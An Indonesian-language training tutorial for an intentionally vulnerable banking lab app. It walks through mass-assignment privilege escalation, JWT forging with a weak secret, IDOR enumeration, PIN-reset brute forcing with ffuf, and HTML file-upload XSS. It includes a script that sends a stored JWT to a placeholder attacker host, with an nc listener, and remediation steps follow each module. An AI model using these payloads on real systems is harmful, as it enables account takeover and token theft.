# Tutorial Praktikum Gov-CSIRT Bank — 4 Modul

**Gov-CSIRT Bank by Vuln Bank**

Panduan ini dipakai peserta. Ikuti langkah berurutan; setiap langkah menjelaskan apa yang
dilakukan, apa yang terlihat, dan mengapa itu terjadi.

> **Hanya untuk lab terisolasi.** Jangan pakai password atau data pribadi asli.

**Modul:** RBAC · IDOR/BOLA · Rate Limiting · File Upload

**Lingkungan:** Gov-CSIRT Bank by Vuln Bank (Flask + PostgreSQL) · Desember 2026

---

## Sebelum mulai

| Item | Nilai |
|---|---|
| URL | `http://<host>:8085` |
| Admin bawaan | `admin` / `admin123` |
| Akun peserta | daftar sendiri lewat halaman **Daftar** |
| Tools | Browser + Burp Suite, atau `curl` |

Ambil token JWT setelah login:

- **Browser:** buka Developer Tools → Console → `localStorage.getItem('jwt_token')`
- **Terminal:**

```bash
BASE=http://127.0.0.1:8085
TOKEN=$(curl -s -H 'Content-Type: application/json' \
  -d '{"username":"peserta01","password":"Peserta123"}' $BASE/login \
  | python3 -c 'import sys,json;print(json.load(sys.stdin)["token"])')
```

Semua request ke `/api/...` memakai header:

```
Authorization: Bearer <TOKEN>
```

---

## Modul 1 — RBAC: dari user biasa menjadi admin

**Tujuan:** membuktikan bahwa peran (`is_admin`) bisa diubah dari sisi klien.

### 1.1 Daftar akun dan perhatikan responsnya

1. Buka `/register`, daftar dengan username `peserta01`.
2. Lihat respons di Burp atau DevTools.

Respons registrasi memuat `debug_data` yang seharusnya tidak perlu dikirim ke klien:
`user_id`, `account_number`, `balance`, `is_admin`, `raw_data`.

Artinya server mengembalikan data internal dan menerima field apa pun dari klien.

### 1.2 Tambahkan field `is_admin` saat registrasi

Di Burp, intersep request `POST /register`, lalu ubah body menjadi:

```json
{
  "username": "rbac01",
  "password": "Pass1234",
  "is_admin": true,
  "balance": 500000
}
```

Atau lewat terminal:

```bash
curl -s -H 'Content-Type: application/json' \
  -d '{"username":"rbac01","password":"Pass1234","is_admin":true,"balance":500000}' \
  $BASE/register
```

Yang terlihat pada respons:

```json
"is_admin": true,
"balance": 500000.0,
"fields_registered": ["username","password","account_number","is_admin","balance"]
```

### 1.3 Gunakan akun baru untuk fungsi admin

1. Login sebagai `rbac01`.
2. Ambil token.
3. Panggil endpoint admin:

```bash
curl -s -H "Authorization: Bearer $RTOKEN" -H 'Content-Type: application/json' \
  -d '{"username":"admin-buatan","password":"Pass1234"}' \
  $BASE/admin/create_admin
```

Jika berhasil, responsnya `Admin berhasil dibuat`. Akun biasa sudah bisa membuat admin.

### 1.4 Alternatif: forge JWT karena secret lemah

Secret JWT aplikasi adalah `secret123`, dan token tidak punya masa berlaku.

Buat token sendiri:

```bash
python3 - <<'PY'
import jwt
print(jwt.encode(
    {"user_id": 2, "username": "peserta01", "is_admin": True},
    "secret123",
    algorithm="HS256"
))
PY
```

Pakai token itu untuk memanggil endpoint admin yang sama. Server menerimanya.

Jika `pyjwt` belum ada: `pip install pyjwt`, atau gunakan jwt.io / JWT Editor di Burp
dengan secret `secret123`.

### 1.5 Kenapa ini terjadi

- Registrasi membangun query `INSERT` dari **semua field** yang dikirim klien.
- `is_admin` dan `balance` tidak masuk allowlist.
- Token menaruh `is_admin` di klaim dan server memercayainya.
- Secret JWT lemah dan tidak ada `exp`.

**Perbaikan:** allowlist field registrasi, jangan pernah menerima `is_admin`/`balance`,
secret acak ≥32 byte, validasi `alg`/`exp`, dan ambil role dari database.

---

## Modul 2 — IDOR / BOLA: melihat data orang lain

**Tujuan:** mengakses objek milik pengguna lain hanya dengan mengganti identifier.

### 2.1 Lihat profil sendiri

```bash
curl -s -H "Authorization: Bearer $TOKEN" $BASE/api/v3/user/2
```

Catat `id`, `account_number`, dan `balance` milik Anda.

### 2.2 Ganti `id` menjadi milik admin

Di Burp Repeater, ubah path `/api/v3/user/2` menjadi `/api/v3/user/1`, lalu kirim.

Atau:

```bash
curl -s -H "Authorization: Bearer $TOKEN" $BASE/api/v3/user/1
```

Respons berisi data admin: `username`, `account_number`, `balance`, `is_admin`.

Coba beberapa id lain:

```bash
for id in $(seq 1 10); do
  echo "== user $id"
  curl -s -H "Authorization: Bearer $TOKEN" $BASE/api/v3/user/$id
  echo
done
```

### 2.3 Riwayat transaksi tanpa login

Buka langsung di browser atau terminal:

```bash
curl -s $BASE/transactions/ADMIN001
```

Tidak ada token, tidak ada pengecekan pemilik. Ganti `ADMIN001` dengan nomor rekening
peserta lain untuk melihat riwayatnya.

### 2.4 Saldo akun siapa pun

```bash
curl -s $BASE/check_balance/ADMIN001
```

Endpoint ini juga tidak memerlukan autentikasi.

### 2.5 Kartu virtual milik peserta lain

1. Peserta A membuat kartu:

```bash
curl -s -X POST -H "Authorization: Bearer $TOKEN_A" -H 'Content-Type: application/json' \
  -d '{"card_limit":1000,"card_type":"standard","currency":"USD"}' \
  $BASE/api/virtual-cards/create
```

2. Catat `card_details.id` (misalnya `1`).
3. Peserta B memakai token sendiri untuk membekukan kartu A:

```bash
curl -s -X POST -H "Authorization: Bearer $TOKEN_B" \
  $BASE/api/virtual-cards/1/toggle-freeze
```

4. Peserta B juga bisa mengubah saldo kartu A:

```bash
curl -s -X POST -H "Authorization: Bearer $TOKEN_B" -H 'Content-Type: application/json' \
  -d '{"current_balance":999999}' \
  $BASE/api/virtual-cards/1/update-limit
```

### 2.6 Kenapa ini terjadi

- Endpoint hanya memeriksa “apakah user login”, bukan “apakah objek ini milik user”.
- ID bersifat sequensial dan mudah ditebak.
- Beberapa endpoint data sama sekali tidak memakai autentikasi.

**Perbaikan:** object-level authorization (`WHERE id = ? AND user_id = ?`), UUID,
autentikasi wajib, dan keluarkan hanya field yang perlu.

---

## Modul 3 — Rate Limiting: brute force PIN reset

**Tujuan:** mengambil alih akun dengan menebak PIN reset 4 digit.

### 3.1 Minta reset password

Siapkan akun target (misalnya `target01`), lalu:

```bash
curl -s -H 'Content-Type: application/json' \
  -d '{"username":"target01"}' \
  $BASE/api/v3/forgot-password
```

Respons hanya mengatakan PIN dikirim. PIN 4 digit (`1000`–`9999`) disimpan di database,
dan endpoint reset tidak membatasi jumlah percobaan.

### 3.2 Brute force PIN

**Burp Intruder:**

1. Kirim request `POST /api/v3/reset-password` ke Intruder.
2. Tandai nilai `reset_pin` sebagai payload.
3. Payload type: Numbers, from `1000` to `9999`, step `1`.
4. Jalankan; cari respons yang berbeda (`Password berhasil direset`).

**ffuf:**

```bash
seq 1000 9999 > pins.txt

ffuf -u $BASE/api/v3/reset-password \
  -X POST -H 'Content-Type: application/json' \
  -d '{"username":"target01","reset_pin":"FUZZ","new_password":"Hacked123"}' \
  -w pins.txt -fr 'PIN reset tidak valid' -t 20
```

### 3.3 Login dengan password baru

```bash
curl -s -H 'Content-Type: application/json' \
  -d '{"username":"target01","password":"Hacked123"}' $BASE/login
```

Jika berhasil, Anda menguasai akun target tanpa pernah tahu PIN aslinya.

### 3.4 Kenapa ini terjadi

- PIN hanya 4 digit.
- Tidak ada rate limit, lockout, atau CAPTCHA.
- PIN tidak kedaluwarsa dan tidak sekali pakai.
- Perbandingan PIN tidak constant-time.

**Perbaikan:** rate limit per akun + IP, lockout, PIN 6–8 digit, hash, expiry,
sekali pakai, dan notifikasi ke pengguna.

---

## Modul 4 — File Upload: menyimpan file aktif

**Tujuan:** mengunggah file HTML/SVG berisi JavaScript dan menjalankannya di browser korban.

### 4.1 Upload normal

1. Login, buka **Dashboard → Profil**.
2. Upload gambar profil.
3. Perhatikan respons `file_path`, misalnya `static/uploads/123456_foto.png`.

File bisa diakses langsung dari webroot.

### 4.2 Bypass validasi

Form hanya menampilkan `accept="image/*"`. Server tidak memeriksa ekstensi, MIME,
maupun isi file.

Buat file HTML:

```bash
printf '<html><body><script>alert(document.domain)</script>upload</body></html>' > evil.html
```

Upload dengan `curl`:

```bash
curl -s -H "Authorization: Bearer $TOKEN" \
  -F 'profile_picture=@evil.html;type=text/html' \
  $BASE/upload_profile_picture
```

Atau di Burp: ganti nama file menjadi `evil.html` dan `Content-Type` menjadi `text/html`.

Buka `file_path` yang dikembalikan:

```
http://<host>:8085/static/uploads/<angka>_evil.html
```

JavaScript dijalankan di origin aplikasi.

### 4.3 Variasi yang bisa dicoba

- `evil.svg` dengan `<script>` di dalamnya.
- `shell.php` — tersimpan, tetapi **tidak dieksekusi** oleh Flask. Buktikan hanya tersimpan.
- File besar tanpa batas ukuran.

### 4.4 Rantai ke pencurian token

Token disimpan di `localStorage` dengan key `jwt_token`. File HTML bisa mengirimkannya
ke host penyerang:

```html
<script>
new Image().src = 'http://<ip-penyerang>:8000/?t=' + localStorage.getItem('jwt_token');
</script>
```

Di mesin penyerang:

```bash
nc -lvnp 8000
```

Buka file hasil upload di browser yang sudah login; token muncul di listener.

### 4.5 Kenapa ini terjadi

- Tidak ada validasi tipe/ekstensi/isi.
- File disimpan di dalam webroot dan disajikan sebagai HTML.
- Token disimpan di `localStorage`, sehingga dapat dibaca JavaScript.

**Perbaikan:** allowlist gambar, verifikasi magic bytes, re-encode, nama acak,
simpan di luar webroot, `Content-Disposition: attachment`, batas ukuran, CSP,
dan jangan simpan token di `localStorage`.

---

## Penutup

### Akar masalah yang sama

| Modul | Akar masalah |
|---|---|
| RBAC | Mass assignment + role dipercaya dari klien + JWT lemah |
| IDOR | Tidak ada object-level authorization |
| Rate limiting | Tidak ada pembatasan percobaan |
| Upload | Tidak ada validasi file dan disajikan dari webroot |

### Checklist remediasi

- [ ] Allowlist field input; jangan pernah menerima `is_admin`/`balance`.
- [ ] Secret JWT kuat, `exp` wajib, role dari database.
- [ ] Cek kepemilikan objek di setiap endpoint.
- [ ] Rate limit + lockout untuk login/reset.
- [ ] Validasi upload, simpan di luar webroot, sajikan sebagai attachment.
- [ ] Jangan simpan token di `localStorage`.

### Reset lab

```bash
docker compose down
rm -f static/uploads/[0-9]*_* 2>/dev/null || true
docker compose up -d
```

Admin bawaan (`admin`/`admin123`) dibuat ulang saat start.
